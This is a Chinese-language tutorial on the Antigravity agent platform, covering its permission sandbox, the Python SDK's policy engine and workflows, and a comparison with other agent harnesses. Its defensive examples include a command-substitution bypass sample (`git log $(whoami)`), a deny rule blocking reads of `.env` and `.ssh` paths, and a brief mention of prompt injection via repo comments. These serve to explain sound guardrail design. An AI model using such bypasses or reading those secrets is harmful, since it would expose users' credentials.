在 `~/.gemini/antigravity-cli/settings.json` 中显式开启沙箱与“沙箱内自动推进”：

```json
{
  "enableTerminalSandbox": true,
  "toolPermission": "proceed-in-sandbox"
}
```

而在 `v1.5.7+` 的支持平台上，`agentMode: "auto"` 会自动打开终端沙箱并对越出沙箱的命令做可逆性自动判断。

---

## 六、公开文档锚点

- 统一权限引擎与预设：[Agent permissions](https://antigravity.google/docs/permissions)
- 原生 OS 终端沙箱：[Terminal sandbox](https://antigravity.google/docs/sandbox)
- 验证与护栏理念篇：[Verification and guardrails](https://antigravity.google/docs/learn/verification-and-guardrails)

---

## 七、常见问答（FAQ）

**Q1：如果我给 `read_url(docs.python.org)` 加了 Allow，浏览器子代理能直接打开它吗？**
不能。`read_url` 只管读取静态网页 Markdown 和终端沙箱出站网络；浏览器子代理操控页面检查的是 **`execute_url`**，下载文件检查的是 **`download_url`**。权限命名空间严格分离，避免“能读文档”被放大成“能替我点网站按钮”。

**Q2：Windows 环境下怎么确保沙箱可用？**
Windows 版原生沙箱基于 AppContainer 进程安全环境，需要 **Windows 11 24H2 及 2026 年 8 月或之后的更新**。在不支持沙箱的宿主上，`Request Review` 会退化为每条终端命令都询问审批。

**Q3：为什么我明明写了 `allow command(git)`，运行 `git log $(whoami)` 还是弹窗问我？**
因为 `$(whoami)` 属于命令替换，可以隐藏任意子命令执行！Antigravity 会自动关闭前缀匹配，强制退回逐字符精确匹配或弹窗询问，这是刻意防范借壳绕过。

---

## 八、直接抄作业检查单

- [ ] 把“打开陌生仓库”和“允许仓库跑可执行定制（Hooks / MCP / Agents）”解耦为显式的 **Workspace Trust** 闸门。
- [ ] 默认开启操作系统原生沙箱，把 **SSH/Env/凭证目录** 与 **未获批出站网络** 设为默认黑名单。
- [ ] 权限引擎严格执行 **`Deny > Ask > Allow`**，并在解析 Shell 命令时对命令替换和危险环境变量禁用前缀匹配。
- [ ] 将认证插件的凭据隔离开主终端环境（Trusted CLI 思路），防止凭据连坐泄露。

---

# 第 8 章：开源 Python SDK 与多端表层选型 —— 什么时候用 App / CLI / IDE / Mobile / SDK

> **一句话心智模型**：**`google-antigravity` Python SDK 不是一个“把 HTTP API 包了一层的薄客户端”，而是直接把打包在 wheel 里的 Go `localharness` 运行时拉起来，通过三层解耦架构给你交出一套自带安全底线、策略引擎、AST 工作流与 OpenTelemetry 观测的可编程智能体内核；而理解它和另外五大产品表层的边界，能让你每次都挑到最省事的干活姿势。**

---

## 一、先选对表层再动代码：六个真实工作场景帮你不选错

新手最容易问：“Antigravity 又是桌面 App，又是 `agy` 命令行，又是 7 款 IDE 插件，还有手机 App、网页端和 Python SDK，我到底该开哪个？”

用生活里的厨房来打比方：
- **Antigravity App（桌面端）**：像装修齐全的**主厨中岛厨房**——仪表盘、烤箱、备菜台一应俱全，适合需要同时照看几道大菜、盯着浏览器实测效果的重型开发。
- **IDE 扩展（VS Code / JetBrains / Xcode 等）**：像嵌在你工位旁的**便携电磁炉**——你正在某个函数里排查类型报错，不想切换窗口，随手叫它改三行看内联 Diff 就完事。
- **CLI（`agy` 与 `agy --hub`）**：像野外露营的**钛合金气炉**——轻巧零负担、能直接塞进 SSH 远程机和 tmux 会话；加上 `--hub` 还能在 `localhost:4400` 支起一张折叠网页餐桌。
- **Mobile（手机 / iPad）**：像揣在口袋里的**对讲机与门禁卡**——你人已经在地铁或会议室，不用写代码，只要看看哪件事卡在 `Needs you`，点一下放行或接管登录墙。
- **Web（`antigravity.google.com`）**：像免洗碗的**共享云端厨房**——临时借用一台没装开发环境的电脑，挂载 GitHub 仓库就能派 Remote Agents 干活。
- **Python SDK（`google-antigravity`）**：像把**中央厨房的标准化灶具搬进自家后院**——你要把智能体接进公司内部工单、CI 流水线、自动化评测或断网内网系统，用 Python 代码精准控制每一道安全门、预算和监控埋点。

| 你的真实工作场景 | 首选表层 | 为什么它最合适？ |
| --- | --- | --- |
| 周一早上同时推进重构、修 UI、跑浏览器验收 | **Antigravity App** | 原生三栏总览、内置浏览器、MCP Apps iframe 与 Sidecars 定时任务最齐全 |
| 已经在 JetBrains / VS Code 断点调试，顺手补单测 | **IDE 扩展** | 直接复用当前标签页、光标选区与编译器报错，内联 `Accept / Reject` 零切屏 |
| 登在远程 Linux / GPU 服务器里排查线上故障 | **CLI `agy` / `--hub`** | 键盘流零桌面依赖，`/btw` 侧问不打断执行，`--hub` 转发端口即享可视化审阅 |
| 下班路上批准外网请求或接管卡住的登录验证 | **Mobile App** | `Needs you` 队列聚合待审批项，支持推送通知与 `Take control` 远程接管 |
| 新手零安装体验或给非研发同事跑文档自动化 | **Web 端** | 打开浏览器挂仓库或 Drive 即可运行隔离云端任务与 Automations |
| 把 AI 嵌进内部服务、PR 自动审查脚本或离线设备 | **Python SDK** | 可编写强类型 `response_schema`、`when` 策略函数、AST 工作流与 OTel 链路 |

记住一个朴素的判断口诀：**一次性查代码用 IDE/CLI，多任务可视化指挥用 App，离座审批用 Mobile，把 Agent 变成公司代码里的一段可测服务，才上 Python SDK。**

---

## 二、生活类比：点外卖（托管 API） vs 把中央厨房搬进自家后院（Python SDK）

如果你需要把智能体塞进公司内部系统，通常有两条路：
- **纯云端托管 REST/gRPC API**：像点外卖，省心、免部署，但餐具和后厨动线全由平台定，没法直接读你内网受保护的代码库或挂接本地 Python 函数。
- **Antigravity Python SDK（`v0.1.24`，Apache-2.0 开源）**：像把整套经过实战打磨的标准化灶具搬进你自己的进程旁。它通过本地进程启动编译好的 **`localharness`（Go 二进制）**，你的 Python 代码掌控全部工具、钩子、审批弹窗、工作区隔离和观测上报，后端既可以连 Gemini / Vertex AI，也可以连本地 **Ollama / LM Studio / vLLM**，甚至能通过 **LiteRT** 在断网设备上离线跑 Gemma 4！

![Antigravity Python SDK 三层架构与核心能力](assets/diagrams/13-antigravity-python-sdk.png)

---

## 三、三层解耦架构：从 10 行上手到底层传输全透明

对照公开文档 [Antigravity SDK overview](https://antigravity.google/docs/sdk/overview) 与开源仓库 [antigravity-sdk-python](https://github.com/google-antigravity/antigravity-sdk-python)，SDK 严格划分为三层：

```text
Your Python app (tools, hooks, policies, triggers)
  |
  v
Layer 1: Agent               Async lifecycle, runner wiring, safety defaults
  |
  v
Layer 2: Conversation        ChatResponse streams, Step history, usage, runners
  |
  v
Layer 3: Connection          ConnectionStrategy <-> localharness (Go binary)
                             over local WebSocket (JSON-serialized protobuf)
```

- **Layer 1（`Agent`）**：极简入口。通过 `async with Agent(config) as agent:` 自动完成启动、校验安全策略底线、挂载工具与清理会话资源。
- **Layer 2（`Conversation`）**：有状态会话引擎。管理 `ChatResponse` 独立流式游标、`Step` 执行轨迹、`ToolCall` / `ToolResult`、Token 统计、上下文压缩事件以及 `HookRunner` / `ToolRunner` / `TriggerRunner`。
- **Layer 3（`Connection`）**：传输与后端适配层。通过本地 WebSocket（JSON 序列化 protobuf）与 Go `localharness` 通讯。三种配置子类共享同一个 `Agent` 类：`LocalAgentConfig`（Gemini / Vertex）、`LiteRTAgentConfig`（端侧离线 Gemma 4）与 `LocalOpenAIAgentConfig`（OpenAI 兼容本地服务）。

### 最小安全可运行范例（Least-Privilege）与 `lifecycle` 生命周期拆解

你可以把 `async with Agent(config) as agent:` 理解成“**租一辆自带安全检查员的工程车**”——发车前检查油量与门禁（校验 `policies` 和工作区），收车时自动熄火、关 WebSocket、回收 Go `localharness` 子进程，绝不留僵尸进程把服务器内存吃爆：

```python
import asyncio
from google.antigravity import Agent, LocalAgentConfig, policy


async def main() -> None:
    # 1. 配置层：显式开启最小权限（先全拒，再单独放行只读工具）
    config = LocalAgentConfig(
        policies=[policy.deny_all(), policy.allow("view_file")],
    )
    # 2. 生命周期层：进入上下文自动拉起 localharness，退出时无论报错与否都可靠清理
    async with Agent(config) as agent:
        # 3. 多轮会话层：每次 chat() 拿到独立的 ChatResponse 流式游标
        response = await agent.chat(
            "Summarize README.md and highlight the main entry points."
        )
        print(await response.text())
        # 同一个会话对象会记住上下文，你可以顺势追问而不必重新描述背景
        follow_up = await agent.chat("Which module should a new contributor read first?")
        print(await follow_up.text())


if __name__ == "__main__":
    asyncio.run(main())
```

**为什么强烈建议用 `async with` 而不是手动调 start/stop？** 因为在真实的批量任务或 Web 接口里，网络超时、用户取消请求、模型返回异常都是家常便饭。如果没放进异步上下文管理器里，某次异常提前 `return`，后台拉起的 `localharness` 进程和临时连接就会悄悄泄漏，跑一夜就能把宿主机端口与文件句柄耗光。

---

## 四、声明式策略引擎（`google.antigravity.policy`）：默认拒绝才是真安全

对照公开文档 [Policies and sandboxing](https://antigravity.google/docs/sdk/policies)，SDK 的默认安全姿态非常强硬：

1. **Shell 默认封锁**：不传 `policies` 时默认生效 `policy.confirm_run_command()`——直接拦截 `run_command`，放行其他已启用工具。
2. **启动安全闸（Startup Safety Guard）**：如果启用的能力里包含写工具或 MCP Server，而你手滑传了个空列表 **`policies=[]`** 且没挂 `PreToolCallDecideHook`，进入 `async with Agent(config)` 会**直接抛出 `ValueError` 拒绝启动**！
3. **子代理全继承**：根 Agent 上配的所有策略，自动约束它派生出的每一个 Subagent 和 Workflow。
4. **移除工具 vs 拒绝调用**：
   - `CapabilitiesConfig.enabled_tools` / `disabled_tools`：直接从 Prompt 里拿掉工具定义（模型根本看不见，省 Token 且杜绝误调）。
   - `policy.deny()` / `policy.ask_user()`：工具仍可见，但在每次调用时按 `when` 条件谓词动态裁决，可向模型返回精准的拒绝原因（例如 `"Destructive schema operations are blocked."`）。

### MCP 细粒度重载与 `when` 条件谓词

```python
from google.antigravity import LocalAgentConfig, policy, types

db_server = types.McpStdioServer(
    name="analytics_db",
    command="python3",
    args=["db_mcp_server.py"],
    force_all_tools_eager=True,
)

config = LocalAgentConfig(
    mcp_servers=[db_server],
    policies=[
        policy.deny_all(),
        policy.allow(db_server),  # 允许 analytics_db/*
        policy.deny(
            db_server,
            ["drop_table", "truncate_table"],
            reason="Destructive schema operations are blocked.",
        ),
    ],
)
```

因为**具体规则优先级高于服务器前缀规则**，所以 `analytics_db` 的其余查询工具照常放行，只有删表和清空表被精准拦下！

更进一步，你可以把 `when` 条件谓词理解成“**门卫大爷手里的核对清单**”——光知道“允许进仓库”不够，还要核对“拿的货是不是危险品”。它支持普通 `dict`、`pydantic.BaseModel` 强类型校验或完整 `types.ToolCall` 三种签名：

```python
from google.antigravity import policy

# 例：允许查文件，但只要路径触碰到 .env 或私钥目录就当场拦下并说明理由
safe_read_policy = policy.deny(
    "view_file",
    when=lambda args: any(secret in str(args.get("path", "")) for secret in (".env", ".ssh")),
    reason="Access to secrets or SSH keys is blocked by policy.",
)
```

这样一来，哪怕模型因为仓库里的恶意注释被“忽悠”着去读 `.env`，你的 Python 策略门卫依然会在工具真正触碰磁盘前把它稳稳按住，并把一句清晰可读的拒绝理由递回给模型，引导它改走安全路径。

---

## 五、`@workflows.define`（Beta）：用 AST 编译把 Python 函数变工作流

对照 [SDK Workflows](https://antigravity.google/docs/sdk/workflows)，SDK 在 `google.antigravity.beta.workflows` 里玩出了一个极有创意的工程设计：

```python
from google.antigravity.beta import workflows

@workflows.define
async def security_audit() -> None:
    """Reads target files, audits them in parallel, and synthesizes findings."""
    workflows.phase("Read and audit files")

    async def audit_file(path: str):
        content = await workflows.call_tool("read_file", Path=path)
        return await workflows.agent(
            f"Identify the primary security issue in `{path}` in one sentence:\n{content}",
            schema={"type": "string"},
            role=f"Audit {path.rsplit('/', 1)[-1]}",
            type_name="file_auditor",
        )

    findings = await workflows.parallel(workflows.args["paths"], audit_file)
    workflows.log("\n".join(str(x) for x in findings))
```

**它底层是怎么工作的？**
装饰器在**导入期（Decoration Time）**提取函数体的 AST，剥离顶部 docstring，把 `workflows.<primitive>` 改写为独立工作流脚本里的顶层原语并校验语法！这样你在写代码时享有完整的 IDE 补全、mypy 类型检查和快速失败校验，而真正执行 `await agent.beta.run_workflow(security_audit, args={...})` 时，脚本会被放进隔离的子进程里运行（因此不能直接引用宿主模块全局变量，所有输入都必须显式通过 `args={...}` 传递）。

---

## 六、可观测性、Token 算术与 OpenTelemetry

在生产环境跑 Agent，最怕“账单爆炸却不知道哪个子代理烧光了 Token”。SDK 在 [Observability, evals, and errors](https://antigravity.google/docs/sdk/observability) 中给出了非常顺手的设计：

1. **三粒度 `UsageMetadata`**：
   - `response.usage_metadata`：单 Turn 快照（后续对话不会覆盖旧对象）
   - `agent.conversation.total_usage`：整个会话累计（含全部子代理）
   - `agent.conversation.trajectory_usages`：按 `trajectory_id` 拆分主代理与每个子代理各自的消耗
   - 原生支持算术运算符：`u1 + u2`、`u2 - u1`、`u * 1.2`（预留 20% 缓冲）、`sum(turn_usages, start=UsageMetadata())`！
2. **注意已废弃字段**：`Step.usage_metadata` 已标记弃用（因为单次模型调用可能产生多个 Step），务必改读上述三个属性。
3. **一行挂载 OpenTelemetry**：`pip install "google-antigravity[otel]"` 后把 `hooks=otel.get_otel_hooks(agent_name="ReleaseBot")` 传进配置，就会自动打出完整的父子 Span 树：
   - `antigravity.session` → `invoke_agent <name>` → `invoke_agent <subagent>` → `antigravity.step.<idx>` → `execute_tool <tool_name>`（同时提醒了 `v0.1.24` 当前版本里子代理 Span 尚未自动关闭等诚实限制，工程透明度满分）。

### `observability` 实战心法：像查水电表一样查 Agent 账单

很多团队上线智能体后的第一声尖叫都是“怎么一晚上烧了几百刀”。如果只打印一个总 Token 数，根本查不出元凶。把 SDK 的观测能力类比成家庭**分室分时电表**：

- **看总表（`agent.conversation.total_usage`）**：先设预算告警线，判断整趟任务划不划算。
- **看分表（`agent.conversation.trajectory_usages`）**：一眼抓出到底是主代理在反复绕弯，还是某一个子代理在死循环搜日志。
- **看峰谷价（缓存 vs 思考 Token）**：如果每次 `response.usage_metadata` 里缓存命中数突然归零，通常是你在每轮请求里动态改了系统前缀或重排了工具顺序；如果 `thoughts_token_count` 暴涨，说明你可能给简单格式转换任务错配了高思考档位。

### 生产落地清单：把 SDK 塞进真实后端服务时别漏这 4 件事

用 Python SDK 跑通 Demo 只需要 10 行代码，但要把一个智能体接进团队的 CI/CD 或线上内部服务，下面四条工程细节决定你会不会半夜被报警叫醒：

1. **预算兜底（`BudgetConfig`）**：一定要给每次运行设硬上限——最大模型调用轮数、最大工具调用次数、以及总 Token 预算。线上遇到异常循环或脏输入仓库时，硬预算能第一时间止损，防止单次任务烧穿月度额度。
2. **明确区分“模型不可见”与“策略运行时拦截”**：只读审查机器人压根不该在系统提示里看到 `run_command` 或 `write_file`，直接用 `CapabilitiesConfig.enabled_tools` 剪掉最省 Token 也最安全；而对于“允许调用但不能删生产表”这种依赖参数的规则，才交给 `policy.deny(..., when=...)` 运行时精准拦截并给模型返回可读的拒绝理由。
3. **强制结构化契约（`response_schema`）**：只要下游程序要解析 Agent 的输出（比如自动给 PR 打标签、写入工单系统或触发发布闸门），就传入 Pydantic 模型或 JSON Schema，绝不要用脆弱的正则表达式去抠自然语言回复。
4. **把 `trajectory_usages` 和 OpenTelemetry 接进监控看板**：把 `response.usage_metadata` 的 `cached_content_token_count` 与 `thoughts_token_count` 分开打点——这样某天成本突然上涨时，你一眼就能分清是“上下文前缀变了导致缓存命中率掉崖”，还是“思考档位调太高导致内部推理 Token 暴涨”。

---

## 七、公开文档锚点

- Python SDK 总览与三层架构：[Antigravity SDK overview](https://antigravity.google/docs/sdk/overview)
- 开源仓库与官方示例：[google-antigravity/antigravity-sdk-python](https://github.com/google-antigravity/antigravity-sdk-python)
- 策略与沙箱 API：[Policies and sandboxing](https://antigravity.google/docs/sdk/policies)
- 编排工作流 API：[Workflows](https://antigravity.google/docs/sdk/workflows)
- Token 统计与 OpenTelemetry：[Observability, evals, and errors](https://antigravity.google/docs/sdk/observability)

---

## 八、常见问答（FAQ）

**Q1：什么时候用 `google-antigravity` Python SDK，什么时候用 `agy -p` 无头命令行？**
如果你只是在 CI 脚本里一次性跑一段自然语言任务，`agy -p` 零代码最快；如果你要往应用里嵌自定义 Python 工具、Pydantic 结构化输出、动态 `when` 策略函数、或 OpenTelemetry 链路追踪，选 Python SDK。

**Q2：为什么我写了 `policies=[policy.allow("view_file")]`，结果别的工具突然全被拒了？**
因为**一旦显式传入非空 `policies=[...]`，就会替换默认的 `confirm_run_command()`，且未匹配到的工具默认 fail-closed（拒绝）**。这是典型的最小权限安全设计，需要什么就显式 `allow` 什么。

**Q3：SDK 支持完全离线无网运行吗？**
支持！使用 `LiteRTAgentConfig` 可在本地跑 Gemma 4（含端侧视觉与 KV 前缀缓存），或者用 `LocalOpenAIAgentConfig` 直连本地 Ollama / LM Studio / vLLM 服务。

---

## 九、直接抄作业检查单

- [ ] 给你的 Agent SDK 加上**启动安全闸**：写工具配空策略直接抛错，杜绝线上裸奔。
- [ ] 把 `UsageMetadata` 做成支持加减乘求和的不可变值对象，并按 **`trajectory_id` 分账追踪每个子代理成本**。
- [ ] 用“**工具移除（省 Token） + 运行时策略（精准拦截）**”双层收口权限边界。
- [ ] 为会话、每轮调用、每个子代理、每个步骤、每次工具调用建立标准 **OpenTelemetry 父子 Span 树**。

---

# 第 9 章：四大架构横向对比与 10 条黄金设计模式 —— Antigravity vs Hermes vs Codex vs Pi

> **一句话心智模型**：**没有“通吃一切场景”的唯一银弹——四套顶级 Agent Harness 各自盯死了一个最痛的核心矛盾：Google Antigravity 解决“平台化多端透明协作”，Hermes Agent（`v1.0.6`）解决“43 阶段管线、自进化与缓存保鲜”，OpenAI Codex（`968b740`）解决“Rust 本地优先强沙箱与多代理总线”，Pi（`v1.8.0`）解决“TypeScript monorepo 极简克制与绝对掌控”。**

---

## 一、生活类比：航空母舰、全能房车、装甲施工车与手摇咖啡机

把四套系统放在一起评“谁最强”，其实就像问“航母和摩托车谁更好”一样没意义。真正懂行的架构师会问：**它们各自把工程预算砸在了哪条刀刃上？**

- **Google Antigravity**：像一座配备指挥大厅、无人机甲板、手机遥控终端和门禁安检的**现代化多端协作平台**——它默认假设你要同时指挥多个任务、需要给人类看计划与验收单、还要把插件/浏览器/权限管得井井有条。
- **Hermes Agent（`04033c29c63` / `v1.0.6`）**：像一辆带太阳能板、大容量记忆仓库、能自己总结路书、还能同时接 21 个对讲机频道的**长续航通用自进化房车**——它在 `43` 个 `turn_*.py` 回合阶段、`37` 个 Provider 插件、Prompt Cache 保鲜、SQLite WAL（Schema v35）+ FTS5、闭环自学习 `SKILL.md` 与 `7` 种内置终端后端（含 `device`）上卷到了极致。
- **OpenAI Codex（`openai/codex` HEAD `968b740`）**：像一台由 **Rust 177 crates** 精密锻造的**本地优先装甲工程施工车**——每一行改动走确定性 `apply-patch` V4A，命令锁在 Linux `bwrap + seccomp`（Landlock 为 legacy）、macOS Seatbelt `(deny default)` 与 Windows ACL 原生沙箱里，同时内置本地 `agent-message-board` 多代理总线、`guardian-v2/v3` 审查与 V8 `code-mode`。
- **Pi（`v1.8.0`）**：像一台没有任何多余按钮、拆开就能看清每一个齿轮的**极简手摇磨豆机**——基于精炼的 TypeScript monorepo 构建，用 JSONL 树状会话、QuickJS/WASM `pi-codemode` 和 `pi-durable` 刻意压低内置复杂度，把全部扩展权交还给开发者自己。

![四大 Agent 架构横向对比](assets/diagrams/14-four-way-comparison.png)

---

## 二、六个关键维度的深度工程权衡

### 1. 推理与模型调度策略
- **Antigravity**：主推 **Orchestrator 单 Turn 双模型协作**（Neon/Carbon 负责规划与遇阻救火，Helium/Hydrogen 吞掉高速执行步骤），兼顾智商、速度与配额。
- **Hermes（`v1.0.6`）**：围绕 **`43` 个 `turn_*.py` 阶段**组织清晰回合管线，支持 **`37` 个 Provider 插件**，将 **Prompt Caching 前缀稳定性**视为“神圣铁律”，宁可延后修改也要守住高缓存命中率。
- **Codex（`968b740`）**：基于 **Rust 177 crates** 围绕高推理编码模型构建本地引擎与多档 reasoning effort 控制，并结合 **`guardian-v2/v3`** 审查与 **V8 `code-mode`** 提升执行安全与编程化工具调用能力。
- **Pi（`v1.8.0`）**：在轻量 **TypeScript monorepo** 内保持透明直连循环，完全不绑定特定厂商，并通过 **QuickJS/WASM `pi-codemode`** 把复杂控制流留给按需代码扩展。

### 2. 人机协作与透明度设计
- **Antigravity** 把 UX 做到了目前行业最完整的高度：**`implementation_plan.md` 阻断门 + 行内划词评论打包 Chip + `walkthrough.md` 验收报告 + 内置浏览器实时光标 + MCP Apps 交互 UI + 手机 Needs you 队列**。
- **Hermes** 强在**多平台异步触达**（**`21` 个平台网关适配器** + 多 Profile 隔离），人在 Telegram/Slack 里就能指挥长程任务并接收 `Curator` 记忆策展反馈。
- **Codex** 强在**终端 TUI / 桌面协作流、标准 Git Diff / PR 审查与确定性 `apply-patch` V4A 补丁**，天然契合高强度工程代码评审心智。
- **Pi** 选择**零界面噪音的纯净终端流**，最受喜欢完全掌控每一条工具调用与分支会话的硬核极客偏爱。

### 3. 记忆、规范与扩展体系
- **Antigravity**：重工程秩序——**5 层发现 + `realpath` 去重 + 双独立 20K 预算池 + Rules/Skills/Plugins/Hooks/Sidecars 五大原语**，适合中大型团队和企业级治理。
- **Hermes**：重长期自进化——**SQLite WAL（Schema v35）+ FTS5 全文检索 + `MEMORY.md` / `USER.md` / `SKILL.md` + `Curator` 自动策展闭环**，越用越懂你。
- **Codex**：重轻量约定与工程闭环——以分层 `AGENTS.md` 指令链、本地持久化状态与仓库脚本环境为主轴。
- **Pi**：重克制组合——基于 **JSONL tree sessions（树状分支会话）**与 **`pi-durable`** 持久化扩展，坚决反对“把一切塞进核心二进制”。

### 4. 多智能体编排与安全隔离
- **Antigravity** 提供了最细腻的编排阶梯：`Single → Orchestrator → Subagents(深≤10) → /run-workflow → /swarm → /boost → /teamwork`；安全层则用 **Workspace Trust + 原生 OS 沙箱 + `Deny > Ask > Allow` 编译入沙箱 + Trusted CLIs** 织出严密防线。
- **Hermes** 提供多 Profile 隔离网关与 **`7` 种内置终端后端（含 `device`）**，覆盖本地与远端执行场景，主打全天候个人助理与多角色长期常驻。
- **Codex** 在本地内置 **`agent-message-board` 多代理总线**协同多个智能体，并依靠 **Linux `bwrap + seccomp`（Landlock 为 legacy）/ macOS Seatbelt `(deny default)` / Windows ACL** 三端原生沙箱与 **`guardian-v2/v3`** 审查护航。
- **Pi** 默认单线程透明执行，把隔离交给开发者外部的容器或受限环境，把核心保持得纤细可读。

---

## 三、从 Google Antigravity 提炼的 10 条黄金设计模式

无论你明天是打算给公司做内部 AI Code Reviewer、SRE 排障机器人，还是垂直业务 Agent，下面这 **10 条可以直接抄作业的黄金设计模式** 都能立刻提升系统下限：

![从 Google Antigravity 提炼的 10 条黄金 Agent 平台设计模式](assets/diagrams/15-antigravity-design-patterns.png)

1. **双模型协作而非入口路由**：把切换时机放进 **Turn 内部**——强模型规划定调，快模型执行，遇阻（例如连续失败 2 次）立刻回交，远胜于在入口瞎猜难度。
2. **Artifacts 里程碑异步审阅**：将黑盒工具调用流收敛为 **Plan 阻断门 + Walkthrough 验收单**，把人类带宽用在最高杠杆的决策点上。
3. **5 层发现 + `realpath` 去重**：清晰规定个人/仓库/全局/跨工具/内置优先级，**Rules 累加、Skills 单胜出**，并在加载前统一解析真实路径杜绝双倍加载。
4. **双独立 20K 预算渐进披露**：常驻规则与工具/技能索引各记各的账，平时只挂轻量摘要，正文与大手册按需翻开；超额先降级为指针而不是粗暴截断。
5. **Negative Triggers 防误触发**：在每条 Skill `description` 末尾写一句 `"Don't use for..."`，技能库膨胀到几十个后依然路由精准。
6. **`Deny > Ask > Allow` + 隐含规则**：策略冲突永远偏安全；允许写隐含允许读，拒绝读隐含拒绝写；把策略直接编译为沙箱挂载与网络白名单。
7. **Workspace Trust 仓库信任门**：静态规范可以先读，可执行 Hooks / MCP / Custom Agents / Python Workflows 必须先经人工显式信任。
8. **确定性流程交还代码**：批处理和固定阶段用 `parallel()` / `pipeline()` Python 脚本驱动，模型只负责按 **JSON Schema** 填表交卷，主会话永不脏。
9. **Swarm 闲置休眠零消耗**：多角色协作走**公共看板 + `@mention` 自动唤醒**，无事成员处于 `waiting` 状态耗费 0 Token，并常备 `@verifier` 与 `@monitor`。
10. **认证与支付权永留人类**：浏览器代理撞上 SSO / MFA / CAPTCHA / 支付页一律主动停下交人接管，上传和危险下载即便在 `Turbo` 模式下也硬拦截。

---

## 四、选型决策速查：你该学谁、抄哪一段？

| 你的真实目标 | 最值得重点借鉴的架构 |
| --- | --- |
| 打造面向全公司研发/产品的多端协作平台 | **Antigravity**（Artifacts + 双模型 + 5 层定制 + 权限编译沙箱） |
| 打造个人 7×24 常驻数字分身与跨聊天工具助手 | **Hermes Agent（`v1.0.6`）**（43 阶段管线 + Schema v35 记忆策展 + 7 种终端后端 + 21 平台网关） |
| 打造高性能本地优先工程编码内核与多代理工作站 | **OpenAI Codex（`968b740`）**（Rust 177 crates + `bwrap+seccomp`/Seatbelt/ACL + `agent-message-board` + `apply-patch` V4A） |
| 打造教学内核、研究原型或高可控终端黑客工具 | **Pi（`v1.8.0`）**（TypeScript monorepo + JSONL tree sessions + QuickJS/WASM `pi-codemode` + `pi-durable`） |

### 给自研团队的“分阶段演进建议”：别第一天就抄全套

看完四套顶级系统的对比，很多团队容易犯的错误是立项第一天就喊出“我们要做双模型 + Swarm + MCP Apps + 自学习记忆 + 21 平台网关”。结果半年过去了，连最基础的任务成功率还没摸稳。更靠谱的演进顺序其实分四步：

- **第一步（第 1～2 周 · 稳住单循环）**：先学 **Pi 与 Codex** 的克制哲学——把最小工具集、工作区隔离、清晰报错和单元测试验证跑通，确保单线程任务的端到端闭环足够可靠。
- **第二步（第 3～4 周 · 建立信任与安全）**：引入 **Antigravity** 的三件核心护栏——`implementation_plan.md` 施工前审批门、唯一的 `walkthrough.md` 证据报告，以及 `Deny > Ask > Allow` + `PreToolUse` 硬拦截。这一步做完，团队才敢真正把任务放心丢给 AI。
- **第三步（第 2 个月 · 控成本与提效率）**：叠加 **Antigravity 渐进披露**（双独立预算池 + 按需加载 `SKILL.md`）与 **Hermes 缓存保鲜铁律**（稳定前缀、合理压缩），把单任务平均 Token 开销压下来；同时把高频跨文件任务升级为 **Orchestrator 双模型协作**。
- **第四步（第 3 个月起 · 按需横向扩展）**：等单机场景已经顺滑，再针对明确的批处理痛点上 `parallel()` / `pipeline()` 动态工作流，针对需要跨模块协同的大改动引入公共看板 Swarm，或者针对个人长期助手场景补充记忆策展与消息网关。

架构之美不在于堆砌多少名词，而在于**每引入一层抽象，都精准消灭一个当下最痛的真实瓶颈**。

---

## 五、公开文档锚点

- 代理模式选型指南：[Choosing an agent pattern](https://antigravity.google/docs/learn/choosing-an-agent-pattern)
- 平台扩展全景指南：[Extending Antigravity](https://antigravity.google/docs/learn/extending-antigravity)
- 验证与护栏工程观：[Verification and guardrails](https://antigravity.google/docs/learn/verification-and-guardrails)
- 同系列兄弟教程入口：[Agent Architecture Lab 研习中心](https://github.com/lihan0421/agent-architecture-lab)

---

## 六、常见问答（FAQ）

**Q1：把 Antigravity 的所有机制全堆进一个小项目里好不好？**
不好！这是初学者最容易犯的过度工程化错误。如果你的工具只有一个固定任务、10 个用户，老老实实从 **Single Thread + 清晰工具 + 单测验证 + 基础策略** 起步。等遇到痛点了再按顺序引入渐进披露、双模型协作和 Swarm。

**Q2：Antigravity 的“双独立 20K 预算”和 Hermes 的“Prompt Cache 保鲜铁律”冲突吗？**
完全不冲突，甚至可以完美叠加！先用渐进披露控制**常驻前缀体积小**，再尽量保持该前缀结构稳定（不随便重排技能列表、不在中途改写规则顺序），就能同时拿满“低 Token 开销”和“高缓存命中率”双重红利。

**Q3：为什么 10 条黄金模式里反复强调“把流程交还给代码”？**
因为概率模型擅长处理模糊语义、生成候选方案、总结异常原因；确定性代码擅长循环不漏项、并发保序、硬权限拦截和状态机转移。把两者各自放回最擅长的边界，系统才真正进得了生产环境。

---

## 七、直接抄作业检查单

- [ ] 画一张自己系统的“**概率推理 vs 确定性代码**”边界图，把所有循环、权限、预算、重试红线移出 Prompt。
- [ ] 在自研 Harness 中优先落地前三件套：**Artifacts 计划门禁 + 渐进披露索引 + `Deny > Ask > Allow` 硬拦截**。
- [ ] 定期对比 Hermes / Codex / Pi / Antigravity 四条路线，防止团队思路陷入单一工具的局部最优。

---

# 第 10 章：手搓实战 Mini-Antigravity —— 6 个纯标准库模块 + 13 项契约测试 + 无 Key 全链路 Demo

> **一句话心智模型**：**真正读懂一个架构的唯一标准，是亲手用最小代码把它的核心不变量写出来并用自动化测试锁死——`mini_antigravity/` 不依赖任何第三方包、不需要 API Key，仅用纯 Python 标准库就能把“5 层发现、渐进披露、Artifacts 门禁、Hooks/权限拦截、双模型回交重规划、并发 Workflow 与 Swarm 看板”完整跑通。**

---

## 一、从 0 到 6 的渐进构建路线图

如果你一口气把 6 个模块全写在一起，调试时会像拆一团乱毛线。我们把构建过程拆成 **Stage 0 → Stage 6** 七个清晰台阶，每走一步都能独立运行和单测验证：

![Mini-Antigravity 6 阶段渐进构建路线图](assets/diagrams/16-mini-antigravity-evolution.png)

而最终落盘在 [`03-antigravity/mini_antigravity/`](https://github.com/lihan0421/agent-architecture-lab/tree/main/03-antigravity/mini_antigravity) 的完整模块蓝图与测试矩阵如下：

![Mini-Antigravity 模块蓝图与 13 项契约测试](assets/diagrams/17-mini-antigravity-blueprint.png)

---

## 二、Stage 0 → Stage 6 逐模块实战走查

### Stage 0：目录约定与零依赖底线
在 `03-antigravity/` 下仅创建两个目录：
- `mini_antigravity/`：`__init__.py`、`artifacts.py`、`customizations.py`、`hooks_policy.py`、`orchestrator.py`、`workflow.py`、`cli.py`
- `tests/`：`test_mini_antigravity.py`（13 项纯 `unittest` 行为契约测试）

